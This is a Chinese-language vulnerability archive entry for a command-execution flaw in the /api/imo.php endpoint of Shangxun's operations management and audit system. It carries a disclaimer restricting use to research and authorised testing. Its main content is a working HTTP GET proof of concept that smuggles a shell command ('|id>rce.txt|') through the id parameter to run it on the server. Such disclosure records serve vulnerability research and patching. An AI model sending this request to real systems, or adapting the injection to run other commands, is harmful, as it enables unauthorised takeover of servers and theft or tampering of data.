---
title: 上讯信息运维管理审计系统 /api/imo.php 命令执行漏洞
cve: ''
severity: 高危
type: 命令执行,HW-2025
vendor: ''
product: 上讯信息运维管理审计系统
published: '2025-07-23'
poc: Public
language: http
source: https://gobysec.net/updates#Shangxun
biupoc_url: https://poc.biu.life/ti/6w3Mwjl_raDuLtwI5pdBghc4i43S0FM1xj6B5sbbL1UDF3JvxYrylgpen4AUzK33dBE00kryhR5sWe6rTa8qJbhZl11ZQBLvW3zQdnZ3wIIhvr5t3gUcM9gP-q4BY0w
references:
- https://nosec.org/m/share/5903.html
- https://blog.csdn.net/m0_47398713/article/details/150023646
- https://blog.csdn.net/2301_77442655/article/details/140386905
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/Sec-Fork/POC-20250106
---

# 上讯信息运维管理审计系统 /api/imo.php 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6w3Mwjl_raDuLtwI5pdBghc4i43S0FM1xj6B5sbbL1UDF3JvxYrylgpen4AUzK33dBE00kryhR5sWe6rTa8qJbhZl11ZQBLvW3zQdnZ3wIIhvr5t3gUcM9gP-q4BY0w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：命令执行,HW-2025
- **影响产品**：上讯信息运维管理审计系统
- **收录日期**：2025-07-23
- **PoC 状态**：Public

## 描述

上讯信息运维管理审计系统是一款专为企业设计的运维管理和审计系统，用于提升运维效率和安全性。系统的 /api/imo.php 接口存在命令执行漏洞，攻击者可以通过发送特制请求，利用盲注方式执行任意命令，可能导致服务器被完全控制，进而造成敏感信息泄露、数据篡改等严重后果。

## PoC

```http
GET /api/imo.php?type=immediate&id=|id>rce.txt| HTTP/1.1
Host: 
Accept: application/json, text/plain, */*
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:138.0) Gecko/20100101 Firefox/138.0
```

独立文件：[`pocs/2025/2025_上讯信息运维管理审计系统-api-imo-php-命令执行漏洞.http`](../../pocs/2025/2025_上讯信息运维管理审计系统-api-imo-php-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Shangxun
- https://nosec.org/m/share/5903.html
- https://blog.csdn.net/m0_47398713/article/details/150023646
- https://blog.csdn.net/2301_77442655/article/details/140386905
- https://github.com/Nriver/wy876-POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/Sec-Fork/POC-20250106
